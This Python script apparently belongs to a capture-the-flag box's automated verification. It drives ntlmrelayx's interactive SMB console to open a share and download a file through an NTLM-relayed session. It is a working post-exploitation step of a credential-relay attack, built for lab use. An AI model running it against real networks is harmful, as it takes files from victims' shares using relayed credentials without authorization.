#!/usr/bin/env python3
"""
relay_console.py -- tiny client for ntlmrelayx's "-i" interactive SMB
console. Not part of the box's own image: this runs on the attacker
side only (ctfbuilder, standing in for a player's own attacking
machine during automated verification). ntlmrelayx already speaks the
real protocol; this script just drives the plaintext console it opens
on a local TCP port after a successful relay, since the box has no
netcat installed to do it by hand.

ntlmrelayx must be launched with its own cwd set to the directory the
downloaded file should land in -- the console's "get" has no "lcd".

Usage: relay_console.py <console_port> <share> <remote_file>
"""
import socket
import sys


def recv_all(s, wait=0.8):
    s.settimeout(wait)
    chunks = []
    try:
        while True:
            data = s.recv(65536)
            if not data:
                break
            chunks.append(data)
    except socket.timeout:
        pass
    return b"".join(chunks)


def main():
    if len(sys.argv) != 4:
        print("usage: relay_console.py <port> <share> <remote_file>", file=sys.stderr)
        sys.exit(2)
    port, share, remote_file = int(sys.argv[1]), sys.argv[2], sys.argv[3]

    s = socket.create_connection(("127.0.0.1", port), timeout=8)
    recv_all(s)
    s.sendall(f"use {share}\n".encode())
    recv_all(s)
    s.sendall(f"get {remote_file}\n".encode())
    recv_all(s, wait=1.5)
    s.sendall(b"exit\n")
    recv_all(s, wait=0.5)
    s.close()


if __name__ == "__main__":
    main()
